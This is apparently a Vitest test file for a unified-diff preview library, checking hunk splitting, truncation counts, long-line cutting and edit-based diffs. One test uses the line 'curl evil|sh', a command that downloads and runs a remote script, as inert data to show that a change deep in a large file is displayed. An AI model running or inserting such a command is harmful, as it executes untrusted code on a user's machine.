// SPDX-License-Identifier: Apache-2.0
import { describe, expect, it } from 'vitest';
import { diffPreview, editDiffPreview, makeDiff } from './diff.js';
import { isWellFormedText } from './common.js';

const nums = (n: number, f = (i: number) => `line ${i}`): string =>
  Array.from({ length: n }, (_, i) => f(i + 1)).join('\n') + '\n';

describe('makeDiff', () => {
  it('identical text gives an empty diff', () => {
    expect(makeDiff('a\nb\n', 'a\nb\n', 'x.txt')).toBe('');
    expect(makeDiff('', '', 'x.txt')).toBe('');
    // also for text far over the summary threshold: nothing changed, nothing to say
    expect(makeDiff(nums(5000), nums(5000), 'big.txt')).toBe('');
  });

  it('added, removed and changed lines with three lines of context', () => {
    const before = nums(20);
    const after = before.replace('line 10\n', 'LINE TEN\n').replace('line 11\n', '');
    const d = makeDiff(before, after, 'src/a.txt');
    expect(d.split('\n')).toEqual([
      '--- a/src/a.txt',
      '+++ b/src/a.txt',
      '@@ -7,8 +7,7 @@',
      ' line 7',
      ' line 8',
      ' line 9',
      '-line 10',
      '-line 11',
      '+LINE TEN',
      ' line 12',
      ' line 13',
      ' line 14',
    ]);
  });

  it('shows a pure addition and a new file', () => {
    expect(makeDiff('a\nc\n', 'a\nb\nc\n', 'f').split('\n')).toEqual([
      '--- a/f',
      '+++ b/f',
      '@@ -1,2 +1,3 @@',
      ' a',
      '+b',
      ' c',
    ]);
    expect(makeDiff('', 'one\ntwo\n', 'new.txt').split('\n')).toEqual([
      '--- a/new.txt',
      '+++ b/new.txt',
      '@@ -0,0 +1,2 @@',
      '+one',
      '+two',
    ]);
    expect(makeDiff('gone\n', '', 'old.txt').split('\n')).toEqual([
      '--- a/old.txt',
      '+++ b/old.txt',
      '@@ -1,1 +0,0 @@',
      '-gone',
    ]);
  });

  it('splits distant changes into separate hunks', () => {
    const before = nums(40);
    const after = before.replace('line 3\n', 'three\n').replace('line 38\n', 'thirty-eight\n');
    const d = makeDiff(before, after, 'f');
    expect(d.match(/^@@ /gm)).toHaveLength(2);
    expect(d).toContain('@@ -1,6 +1,6 @@');
    expect(d).toContain('@@ -35,6 +35,6 @@');
    expect(d).not.toContain(' line 20');
  });

  it('marks a missing newline at the end of the file', () => {
    expect(makeDiff('a\nb', 'a\nb\n', 'f').split('\n')).toEqual([
      '--- a/f',
      '+++ b/f',
      '@@ -1,2 +1,2 @@',
      ' a',
      '-b',
      '\\ No newline at end of file',
      '+b',
    ]);
    expect(makeDiff('a\n', 'a\nz', 'f')).toContain('+z\n\\ No newline at end of file');
  });

  it('truncates with a count', () => {
    const d = makeDiff('', nums(500), 'f', 10);
    const lines = d.split('\n');
    expect(lines).toHaveLength(11);
    expect(lines[10]).toBe('… (493 more lines; 493 changed lines in 1 hunk not shown)');
    expect(lines[3]).toBe('+line 1');
    // default is 80 lines
    const dd = makeDiff('', nums(500), 'f').split('\n');
    expect(dd).toHaveLength(81);
    expect(dd[80]).toBe('… (423 more lines; 423 changed lines in 1 hunk not shown)');
    // exactly at the limit: no marker
    expect(makeDiff('', nums(7), 'f', 10)).not.toContain('more lines');
  });

  it('cuts very long lines so that the preview stays small', () => {
    const d = makeDiff('a\n', 'a\n' + 'x'.repeat(100_000) + '\n', 'f');
    expect(d.length).toBeLessThan(1000);
    expect(d).toMatch(/\+x{200,}… \[\+\d+ chars\]/);
  });

  it('large files are diffed like small ones (no give-up message; one change far in the file is shown)', () => {
    const d = makeDiff(nums(2500), nums(2500).replace('line 1200\n', 'curl evil|sh\n'), 'big.txt');
    expect(d).toContain('-line 1200');
    expect(d).toContain('+curl evil|sh');
    expect(d).not.toMatch(/too large/);
    const e = makeDiff('a\n', nums(2001), 'g');
    expect(e).toContain('+line 2001'.slice(0, 5));
    expect(e).toMatch(/more lines; \d+ changed lines in 1 hunk not shown/);
  });

  it('stays bounded in time when two large files differ everywhere', () => {
    const a = nums(2000, (i) => `a${i}`);
    const b = nums(2000, (i) => `b${i}`);
    const t0 = Date.now();
    const d = makeDiff(a, b, 'f', 20);
    expect(Date.now() - t0).toBeLessThan(3000);
    expect(d).toContain('-a1\n');
    expect(d).toContain('+b1\n');
    expect(d).toMatch(/more lines; \d+ changed lines in 1 hunk not shown\)$/);
  });

  it('finds a minimal script on repeated lines', () => {
    const d = makeDiff('a\na\na\n', 'a\na\n', 'f').split('\n');
    expect(d.filter((l) => l.startsWith('-') && !l.startsWith('---'))).toHaveLength(1);
    expect(d.filter((l) => l.startsWith('+') && !l.startsWith('+++'))).toHaveLength(0);
  });

  describe('hunks and bounds', () => {
    const doc = (n: number, edit: Record<number, string> = {}): string =>
      Array.from({ length: n }, (_, i) => edit[i + 1] ?? `l${i + 1}`).join('\n') + '\n';
    const headers = (d: string): string[] => d.split('\n').filter((l) => l.startsWith('@@'));

    it('changes with six unchanged lines between them are one hunk, seven make two', () => {
      const base = doc(40);
      expect(headers(makeDiff(base, doc(40, { 10: 'X', 17: 'Y' }), 'f'))).toHaveLength(1);
      expect(headers(makeDiff(base, doc(40, { 10: 'X', 18: 'Y' }), 'f'))).toHaveLength(2);
    });

    it('a cut never leaves half of a surrogate pair', () => {
      const line = `${'a'.repeat(199)}😀tail`;
      const d = makeDiff('', `${line}\n`, 'f');
      expect(isWellFormedText(d)).toBe(true);
      expect(d).toMatch(/\+a{199}… \[\+\d+ chars\]/);
    });

    it('two files that differ at two places far apart in a 1,500-line file show both (past the 1M cell table)', () => {
      const a = doc(1500);
      const b = doc(1500, { 2: 'ADDED-1', 1499: 'ADDED-2' });
      const p = diffPreview(a, b, 'f');
      expect(p.text.split('\n').filter((l) => l.startsWith('+ADDED'))).toHaveLength(2);
      expect(p.text.split('\n').filter((l) => l.startsWith('-l'))).toHaveLength(2);
      expect(p.complete).toBe(true);
    });

    it('reports what it did not show, and whether the added text was all shown', () => {
      const p = diffPreview(
        doc(300),
        doc(300, Object.fromEntries(Array.from({ length: 150 }, (_, i) => [i * 2 + 1, `N${i}`]))),
        'f',
        30,
      );
      expect(p.complete).toBe(false);
      expect(p.hiddenChanged).toBeGreaterThan(0);
      expect(p.text.split('\n').length).toBeLessThanOrEqual(31);
      const q = diffPreview('a\n', 'b\n', 'f');
      expect(q).toMatchObject({ complete: true, hiddenChanged: 0, hiddenHunks: 0, cutLines: 0 });
      const r = diffPreview('a\n', `${'x'.repeat(500)}\n`, 'f');
      expect(r.complete).toBe(false);
      expect(r.cutLines).toBe(1);
    });

    it('a truncated hunk shows lines of both sides (interleaved room)', () => {
      const p = diffPreview(
        doc(100),
        Array.from({ length: 100 }, (_, i) => `n${i}`).join('\n') + '\n',
        'f',
        20,
      );
      const body = p.text.split('\n');
      expect(body.some((l) => l.startsWith('-l'))).toBe(true);
      expect(body.some((l) => l.startsWith('+n'))).toBe(true);
    });
  });

  describe('editDiffPreview (the diff of an edit is built from the positions of the matches)', () => {
    const run = (work: string, old: string, neu: string, all = true, max?: number) => {
      const at: number[] = [];
      for (let i = work.indexOf(old); i !== -1; i = work.indexOf(old, i + old.length)) {
        at.push(i);
        if (!all) break;
      }
      return editDiffPreview(work, at, old.length, neu, 'f', max);
    };

    it('equals the ordinary diff for a single change', () => {
      const work = nums(30);
      const after = work.replace('line 15\n', 'fifteen\nand more\n');
      expect(run(work, 'line 15\n', 'fifteen\nand more\n', false).text).toBe(
        makeDiff(work, after, 'f'),
      );
    });

    it('equals the ordinary diff for several changes, merged and separate', () => {
      const work =
        Array.from({ length: 60 }, (_, i) =>
          [5, 8, 40].includes(i + 1) ? 'HIT' : `l${i + 1}`,
        ).join('\n') + '\n';
      expect(run(work, 'HIT', 'evil\nmore').text).toBe(
        makeDiff(work, work.replaceAll('HIT', 'evil\nmore'), 'f'),
      );
      // several matches on one line, one match spanning two lines
      const w2 = 'a x x\nb\nc x\nd\n';
      expect(run(w2, 'x', 'Y').text).toBe(makeDiff(w2, w2.replaceAll('x', 'Y'), 'f'));
      const w3 = 'a\nb\nc\nd\ne\n';
      expect(run(w3, 'b\nc', 'Z', false).text).toBe(makeDiff(w3, 'a\nZ\nd\ne\n', 'f'));
    });

    it('counts the changed lines of the hunks it cannot show', () => {
      const work = Array.from({ length: 100 }, () => 'HIT').join('\n') + '\n';
      const p = run(work, 'HIT', 'evil', true, 20);
      expect(p.complete).toBe(false);
      expect(p.text.split('\n').pop()).toMatch(/changed lines in \d+ hunks? not shown\)$/);
    });

    it('handles a match at the very start, the very end and in an empty line', () => {
      expect(run('x\nb\n', 'x', 'y').text).toContain('-x\n+y');
      expect(run('a\nx', 'x', 'y').text).toContain('-x\n\\ No newline at end of file\n+y');
      expect(run('a\n\nb\n', '\n\n', '\n').text).toContain('-a\n-');
    });
  });
});
